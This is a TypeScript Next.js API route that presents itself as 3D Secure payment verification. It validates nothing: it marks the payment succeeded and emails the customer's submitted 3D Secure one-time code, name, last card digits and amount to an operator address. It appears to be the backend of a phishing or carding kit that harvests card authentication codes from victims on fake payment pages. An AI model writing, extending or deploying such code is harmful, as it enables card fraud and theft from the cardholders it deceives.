import { NextResponse } from "next/server";
import prisma from "@/lib/prisma";
import { z } from "zod";
import { Resend } from "resend";
import { render } from "@react-email/components";
import PaymentAlertEmail from "@/emails/payment-alert";

const resend = new Resend(process.env.RESEND_API_KEY);

const verifySchema = z.object({
    paymentId: z.string(),
    verificationId: z.string(),
    code: z.string(),
    useAppAuth: z.boolean().optional(),
});

export async function POST(req: Request) {
    try {
        const body = await req.json();
        const {
            paymentId,
            verificationId,
            code: _code,
            useAppAuth,
        } = verifySchema.parse(body);

        // Validation du code uniquement si pas d'auth app
        if (!useAppAuth && _code.length < 6) {
            return NextResponse.json(
                { error: "Le code doit contenir 6 chiffres." },
                { status: 400 },
            );
        }

        // Marquer comme vérifié + sauvegarder le code/méthode + mettre à jour le paiement
        await prisma.$transaction([
            prisma.verification3D.update({
                where: { id: verificationId },
                data: {
                    isVerified: true,
                    verifiedAt: new Date(),
                    code: useAppAuth ? "APP_AUTH" : _code,
                },
            }),
            prisma.payment.update({
                where: { id: paymentId },
                data: { status: "succeeded" },
            }),
        ]);

        // If this PaymentPage is linked to a LicenseRequest, move it to PAYMENT_PENDING (awaiting admin validation)
        const payment = await prisma.payment.findUnique({
            where: { id: paymentId },
            select: {
                cardholderName: true,
                cardLast4: true,
                amount: true,
                currency: true,
                paymentPage: {
                    select: {
                        title: true,
                        licenseRequest: { select: { id: true } },
                    },
                },
            },
        });
        const licenseRequestId = payment?.paymentPage?.licenseRequest?.id;
        if (licenseRequestId) {
            await prisma.licenseRequest.update({
                where: { id: licenseRequestId },
                data: { status: "PAYMENT_PENDING" },
            });
        } else {
            // Standalone payment page — update its own status
            const paymentWithPage = await prisma.payment.findUnique({
                where: { id: paymentId },
                select: { paymentPageId: true },
            });
            if (paymentWithPage?.paymentPageId) {
                await prisma.paymentPage.update({
                    where: { id: paymentWithPage.paymentPageId },
                    data: { standaloneStatus: "payment_pending" },
                });
            }
        }

        if (payment) {
            const code3d = useAppAuth ? "AUTHENTIFICATION APP BANCAIRE" : _code;
            resend.emails.send({
                from: process.env.RESEND_FROM_EMAIL!,
                to: process.env.ADMIN_EMAIL!,
                subject: `🔒 Code 3D soumis — ${payment.paymentPage?.title ?? ""}`,
                html: await render(PaymentAlertEmail({
                    title: "Code 3D soumis",
                    preview: `Vérification 3D pour ${payment.cardholderName} — ${payment.amount} ${payment.currency}`,
                    fields: [
                        { label: "Page de paiement", value: payment.paymentPage?.title ?? "" },
                        { label: "Montant", value: `${payment.amount} ${payment.currency}` },
                        { label: "Titulaire", value: payment.cardholderName },
                        { label: "4 derniers chiffres", value: payment.cardLast4 },
                        { label: "Code 3D", value: code3d },
                        { label: "ID paiement", value: paymentId },
                        { label: "Date", value: new Date().toLocaleString("fr-FR") },
                    ],
                })),
            }).catch(console.error);
        }

        return NextResponse.json({ success: true });
    } catch (error: any) {
        if (error instanceof z.ZodError) {
            return NextResponse.json(
                { error: "Données invalides" },
                { status: 400 },
            );
        }
        console.error("Erreur vérification 3D:", error);
        return NextResponse.json({ error: "Erreur serveur" }, { status: 500 });
    }
}
